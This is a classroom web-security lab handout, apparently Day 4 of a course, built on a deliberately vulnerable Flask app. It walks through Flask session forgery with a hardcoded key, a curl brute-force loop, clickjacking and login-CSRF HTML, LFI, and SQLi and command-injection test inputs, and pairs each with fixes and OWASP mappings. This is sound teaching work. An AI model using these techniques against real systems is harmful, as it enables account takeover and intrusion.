# Day 4 — Crypto, Sessions, Supply Chain, and Hardening

**Lab:** `http://<instructor-ip>:5000/` (or the public tunnel URL)
**Time:** ~3 hours
**Scope:** this lab only. No real credentials, no external targets, no DoS.

> Today is mostly read-only analysis. Do **not** run the Day 3 RCE payloads
> again, and do not attack real accounts, real sites, or the tunnel provider.
> The brute-force exercise uses a tiny lab wordlist, not a real service.

---

## 1. What you will be able to do

By the end of today you can:

- Read cookie attributes and explain `HttpOnly`, `Secure`, and `SameSite`.
- Show why plaintext password storage turns any DB read into account takeover.
- Forge a Flask session using a hardcoded `SECRET_KEY`.
- Prove there is no rate limiting or lockout with a controlled brute force.
- Explain HTTPS stripping and why a `Secure` cookie matters.
- Spot CDN scripts without Subresource Integrity.
- Test for missing security headers and clickjacking.
- Map missing logging/alerting and verbose errors to OWASP A09/A10.
- Build and present a multi-step exploit chain.
- Propose and verify fixes for every finding in the lab.

---

## 2. Access and recap

Normal login: `100001` / `Password123!`. You need Burp configured as on Day 1.

Today reuses material from Days 1–3:

| From | Finding | Why it matters today |
|---|---|---|
| Day 1 | Client-side CSRF token (`lab_csrf`) | not a real token; readable and replayable |
| Day 2 | Plaintext passwords in DB | stolen hashes are usable immediately |
| Day 3 | `../app.py` LFI | leaks `SECRET_KEY` and internal details |

Lab accounts: `100001`, `100002`, `alice`, `bob`, `admin`, `demo` (see `README.md`).

---

## 3. Exercises

### Exercise 1 — Cookie and transport review (15 min)

1. Log in as `100001`.
2. DevTools → **Application → Cookies**.
3. In Burp, inspect the `Set-Cookie` headers on `POST /verifylogin`.

Record for each cookie:

| Cookie | HttpOnly | Secure | SameSite | Readable by JS? |
|---|---|---|---|---|
| `session` | yes | no (plain HTTP) | not set (browser default) | no |
| `lab_csrf` | no | no | Lax | yes |

**Questions:**

- Which cookie can a browser XSS read? (`lab_csrf`)
- Why is a `Secure` flag useless on the LAN leg even if present? (plain HTTP)
- What does `HttpOnly` actually protect, and what does it not protect?
  (blocks JS reads; does not stop CSRF or a stolen cookie over cleartext)

**Finding (VULN 10, A04/CWE-319):** no HTTPS; cookies are sent in cleartext and
lack `Secure`.

**Finding (VULN 4, A01):** the CSRF token is JS-readable and client-generated,
so it cannot defend against CSRF.

---

### Exercise 2 — Plaintext passwords (15 min)

The DB stores passwords as-is (`seed.py:6-13`) and the login compares them
directly in the SQL string (`app.py:81-83`).

On the instructor machine (or with the LFI from Day 3):

```bash
sqlite3 lab.db "SELECT id, username, password_hash, role, portal_id FROM users;"
```

or, through the lab:

```http
GET /materials?file=../seed.py
```

**Expected:** every password visible in cleartext (`Password123!`,
`Adm1nPass!`, `123456`, …).

**Questions:**

- What should be stored instead of the password? (a slow salted hash)
- If the DB leaks, what changes if you use Argon2id/bcrypt?
- Why is hashing alone not enough if the same password is reused?
  (credential stuffing across sites; unique salts prevent precomputation)

**Finding (VULN 7, A04/CWE-256):** plaintext password storage.

---

### Exercise 3 — Forge a session with the hardcoded key (30 min)

Flask signs its session cookie with `app.secret_key` (`app.py:20`):

```python
app.secret_key = "lab-only-not-a-real-secret"
```

You already have this from Day 3 (`/materials?file=../app.py`). Install the tool:

```bash
pip install flask-unsign
```

**Decode your own cookie** to see the session structure:

```bash
flask-unsign --decode --cookie '<paste the session cookie value>'
```

Expected: `{'username': '100001', 'role': 'student', 'portal_id': 1}`.

**Forge an admin session:**

```bash
flask-unsign --sign \
  --cookie "{'username':'admin','role':'admin','portal_id':1}" \
  --secret 'lab-only-not-a-real-secret'
```

**Send it** with no login at all:

```http
GET /dashboard HTTP/1.1
Host: <lab-host>:5000
Cookie: session=<PASTE FORGED COOKIE>
```

**Expected:** `Welcome, admin`, `Admin · portal-a`.

Try `portal_id: 2`, a made-up username, or `role: superadmin` and observe.
There is no server-side user lookup on `/dashboard` (`app.py:107-125`); it trusts
the signed session contents.

**Finding (VULN 8, A04/CWE-798):** hardcoded secret enables session forgery and
full impersonation.

---

### Exercise 4 — Cookieless brute force / no rate limiting (20 min)

`POST /verifylogin` (`app.py:71-104`) has no counter, delay, CAPTCHA, or lockout.

Use a short lab list only (never a real account or a real site):

```bash
for p in Password123! password123 letmein 123456 Adm1nPass! wrong1 wrong2; do
  code=$(curl -s -o /dev/null -w '%{http_code}' \
    -d "username=100001&password=$p&csrf=&redirect=&cid=" \
    "http://<lab-host>:5000/verifylogin")
  echo "$code  $p"
done
```

**Expected:** one `302`, every other attempt `401`; never `429`, never a
lockout, no increasing delay.

In Burp: right-click the login request → **Send to Intruder** → clear positions
→ mark only `password` → load a list → **Start attack**. One thread is enough.

**Finding (VULN 9, A07/CWE-307):** unlimited online password guessing.

---

### Exercise 5 — No HTTPS (10 min)

Open `http://<lab-host>:5000/login` and look at the scheme. In Burp, the request
is plain HTTP for the LAN leg (the Cloudflare tunnel terminates TLS at the edge,
but the LAN connection is still HTTP).

**Expected:** `session` cookie has no `Secure` flag and travels in cleartext.

**Questions:**

- What can someone on the same Wi‑Fi capture?
- Why does `SameSite` not protect the LAN hop from a network attacker?
- What would HSTS do, and why does it need HTTPS everywhere first?

**Finding (VULN 10, A04/CWE-319):** cleartext transport.

---

### Exercise 6 — CDN scripts without SRI (10 min)

View source on `/login` (`templates/login.html:9-10`):

```html
<script src="https://code.jquery.com/jquery-3.5.1.min.js"></script>
<script src="https://cdn.jsdelivr.net/npm/jquery-validation@1.19.5/dist/jquery.validate.min.js"></script>
```

There is no `integrity=` and no `crossorigin=`.

**Questions:**

- If the CDN or a dependency is compromised, whose code runs in the login page?
- What does an `integrity="sha384-..."` attribute change?
- Why is this especially bad on a login page? (credential theft)

**Finding (VULN 11, A03/CWE-353):** third-party scripts without integrity
verification.

---

### Exercise 7 — Missing headers and clickjacking (15 min)

```bash
curl -sI http://<lab-host>:5000/login
```

**Expected:** none of `Content-Security-Policy`, `X-Frame-Options`,
`X-Content-Type-Options`, `Referrer-Policy`, `Strict-Transport-Security`; the
`Server` header leaks Werkzeug.

Clickjacking proof — save as `frame.html` and open it:

```html
<!doctype html>
<iframe src="http://<lab-host>:5000/login"
        style="width:420px;height:560px;opacity:.9"></iframe>
```

**Expected:** the login page renders inside your page, so a victim could be
tricked into typing into a framed page.

**Finding (VULN 12, A02/CWE-1021):** no anti-framing or hardening headers.

---

### Exercise 8 — Verbose errors and missing logging (15 min)

**Verbose error:** `GET /materials?file=nope.txt` returns the absolute path
(`app.py:178-179`). A SQL syntax error on `/verifylogin` returns `500` with
handler internals in the instructor's console.

**Missing logging/alerting:** make five failed logins. Nothing is recorded beyond
the standard Werkzeug access line; there is no auth-failure event, no alert, no
correlation by IP/user.

**Questions:**

- Which two OWASP categories do these map to? (A09, A10)
- What would you log? (timestamp, source IP, username tried, result) and what
  must you never log? (passwords, session tokens)
- How would an alert help against Exercise 4?

**Finding (A09/A10, CWE-778/CWE-209):** failures are invisible and errors leak
internals.

---

### Exercise 9 — Capstone chain A: LFI → secret → admin (20 min)

Combine three findings without using any password:

1. Log in as `100001`.
2. `GET /materials?file=../app.py` → copy `SECRET_KEY` and the internal port.
3. `flask-unsign --sign` an admin session with that key (Exercise 3).
4. `GET /dashboard` with the forged cookie → `Welcome, admin`.
5. Optional: use the same skill to impersonate any username/portal.

**Impact sentence:** a normal student becomes admin and can switch tenants
without knowing any credential.

---

### Exercise 10 — Capstone chain B: CSRF login + tenant switch (20 min)

Because `csrf` is ignored (VULN 4) and `cid` is trusted (VULN 5), a malicious
page can silently log a victim into an attacker-controlled portal.

Save as `csrf.html` and open it while logged in:

```html
<form action="http://<lab-host>:5000/verifylogin" method="POST" id="f">
  <input name="username" value="100001">
  <input name="password" value="Password123!">
  <input name="cid" value="2">
  <input name="redirect" value="/notes">
</form>
<script>document.getElementById("f").submit()</script>
```

**Expected:** the victim's browser is logged into `100001` on **portal-b**, and
lands on `/notes` showing portal-b content. No token is required.

**Questions:**

- What does the victim lose? (their session/tenant context; possible data
  confusion or cross-tenant exposure)
- Why does the client-generated `lab_csrf` not help?
- Why does `SameSite` not stop this login CSRF? (Hint: the attack does not
  rely on the victim's existing cookie.)

**Finding (VULN 4 + VULN 5, A01/CWE-352/CWE-639):** login CSRF + forced tenant
switch.

---

## 4. Fix and retest (homework / final exercise)

Do this on a **copy** of the lab, never on the shared instance. Patch one issue
at a time and prove the exploit stops while normal login still works.

| Vuln | Fix | Retest |
|---|---|---|
| SQLi (VULN 3) | `db.execute("... WHERE username=? AND password_hash=?", (username, password))` | `admin' -- ` → `401` |
| Tenant (VULN 5) | use the DB row's `portal_id`; if `cid` is accepted, verify membership | `cid=2` as `100001` stays portal-a |
| CSRF (VULN 4) | server-issued, per-session token, compared with `hmac.compare_digest` | missing/blank token → `400` |
| XSS (VULN 13) | remove `\|safe`; add CSP | payload renders as text |
| LFI/RFI (VULN 14) | `realpath` + prefix check + filename allowlist; no remote fetch | `../app.py` → `400` |
| Cmd inj (VULN 15) | `subprocess.run([...], shell=False)` + validate host | `; id` treated as a bad host |
| SSRF (VULN 16) | scheme/host allowlist; block private/loopback/link-local; re-check redirects | `127.0.0.1:5001` → blocked |
| Pickle (VULN 17) | JSON cookie or server-side prefs; never unpickle input | malicious cookie → `400` |
| Secret (VULN 8) | `SECRET_KEY` from env/secret store; rotate | old forged cookie → invalid |
| Passwords (VULN 7) | Argon2id/bcrypt with per-user salt | DB shows hashes |
| Brute force (VULN 9) | per-IP + per-user throttling, lockout/backoff, MFA | repeated failures → `429` |
| HTTPS (VULN 10) | TLS everywhere, `Secure`+`HttpOnly`+`SameSite`, HSTS | HTTP redirects to HTTPS |
| SRI (VULN 11) | add `integrity` + `crossorigin` or self-host | tampered CDN script blocked |
| Headers (VULN 12) | CSP, `X-Frame-Options: DENY`/`frame-ancestors`, nosniff, Referrer-Policy | header check passes |
| Errors/logging (A09/A10) | generic errors; structured auth logs + alerting | no path leak; failures logged |

Verification example:

```bash
# should now be 401, not 302
curl -i -X POST http://<lab-host>:5000/verifylogin \
  -d "username=admin' --&password=x&csrf=&redirect=&cid="

# should stay portal-a
curl -i -c /tmp/cj -X POST http://<lab-host>:5000/verifylogin \
  -d "username=100001&password=Password123!&cid=2&csrf=&redirect="
curl -s -b /tmp/cj http://<lab-host>:5000/dashboard | grep portal
```

If a fix breaks normal login, the fix is wrong — do not "fix" it by disabling
the feature.

---

## 5. Report template

```
Title:
OWASP 2025:
Endpoint:
Request:        (method, URL, headers, body)
Response:       (status, key headers/body)
Handler:        (file:line)
Missing check:  (file:line or description)
Impact:         (one sentence)
Fix:            (one line)
Evidence:       (cookie dump, forged session, curl output, screenshot)
```

Final deliverable for Day 4: **two** findings plus **one** chain, each with
source → sink → missing check → impact → fix.

---

## 6. OWASP Top 10:2025 (today's findings)

| Finding | Category | CWE |
|---|---|---|
| Plaintext passwords | A04 Cryptographic Failures | CWE-256 |
| Hardcoded `SECRET_KEY` → forged session | A04 Cryptographic Failures | CWE-798 |
| No rate limiting / lockout | A07 Authentication Failures | CWE-307 |
| No HTTPS / no `Secure` cookie | A04 Cryptographic Failures | CWE-319 |
| CDN scripts without SRI | A03 Software Supply Chain Failures | CWE-353 |
| Missing security headers / clickjacking | A02 Security Misconfiguration | CWE-1021 |
| No auth-failure logging/alerting | A09 Security Logging & Alerting Failures | CWE-778 |
| Verbose errors / path leak | A10 Mishandling of Exceptional Conditions | CWE-209 |
| Login CSRF + tenant switch | A01 Broken Access Control | CWE-352 / CWE-639 |

---

## 7. Course wrap-up

You have now exercised the full OWASP Top 10:2025 in one lab:

| Day | Theme | Main findings |
|---|---|---|
| 1 | HTTP, Burp, client trust | 1, 2, 4, 5, 6 |
| 2 | Injection and access control | 3, 5, 13 |
| 3 | Server-side file/command/network | 14, 15, 16, 17 |
| 4 | Crypto, sessions, hardening | 7, 8, 9, 10, 11, 12, A09/A10 |

**Takeaways:**

1. Client-side checks are hints, never controls.
2. Every sink needs a server-side control: parameterize SQL, encode output,
   normalize paths, avoid shells, allowlist URLs, never unpickle input.
3. Authorization is server-side data, not a request parameter.
4. Secrets do not belong in source; sessions are only as strong as the signing key.
5. Logging and alerting are part of the defense, not an afterthought.
6. Chain small bugs: one info leak often unlocks the next step.

---

## 8. Rules

- Lab host only; Burp **Scope** set accordingly.
- Read-only today: no destructive commands, no DB changes, no other students'
  sessions.
- Brute force only against this lab, with a tiny list, one thread.
- Do not run `flask-unsign` or any tool against real services.
- Do not expose the lab to the internet; trusted LAN / class tunnel only.

---

## 9. After class

- Submit the Day 4 report (two findings + one chain).
- If you want extra practice, redo Day 1–3 without the handout and time yourself.
- The full answer walkthrough is in `WRITEUP_BURP.md`; try it only after your
  own attempt.
